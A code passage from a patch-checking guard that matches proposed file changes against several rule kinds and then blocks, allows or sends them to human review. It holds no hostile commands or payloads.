            reason: `one line this fix writes has ${what} in it. A fix for an error shouldn't need that, so we won't draft it — copy the write-up and make the change yourself`,
            evidence,
          });
        }
      }
      seen.add(normalised);
      continue;
    }
    // A content rule has no `before` to diff against — a brand-new page is
    // its normal case, not a degraded one — so it is judged on its own bytes
    // and never routes through the unreadable/review path below.
    if (rule.kind === 'content') {
      if (f.content.includes(MASK)) {
        violations.push({
          path: f.path,
          reason: "the file contains this guard's own marker, so it cannot be judged safely",
          evidence: MASK,
        });
        continue;
      }
      checkContentRule(f.path, f.content, rule, violations);
      continue;
    }

    if (f.before === undefined) {
      unreadable = true;
      continue;
    }
    if (f.content.includes(MASK) || f.before.includes(MASK)) {
      violations.push({
        path: f.path,
        reason: "the file contains this guard's own marker, so it cannot be judged safely",
        evidence: MASK,
      });
      continue;
    }

    if (rule.kind === 'tag') {
      checkTagRule(f.path, f.before, f.content, rule, ruleId, violations, expectOrigin);
    } else if (rule.kind === 'attr-upgrade') {
      checkAttrUpgradeRule(f.path, f.before, f.content, rule, ruleId, violations, expectOrigin);
    } else {
      checkLineRule(f.path, f.before, f.content, rule, violations, expectOrigin, budget);
    }
  }

  if (rule.kind === 'error-fix' && changed > rule.maxChangedLines) {
    violations.push({
      path: '',
      reason: `the patch changes ${changed} lines; ${ruleId} changes at most ${rule.maxChangedLines} in a whole patch`,
      evidence: ruleId,
    });
  }
  if (violations.length > 0) return verdict('block');
  if (unreadable) {
    notes.push(
      'at least one file arrived without the version it replaces, so there is no diff to match ' +
        'against the rule that proposed it — a person has to read this one',
    );
    return verdict('review');
  }
  return verdict('allow');
}
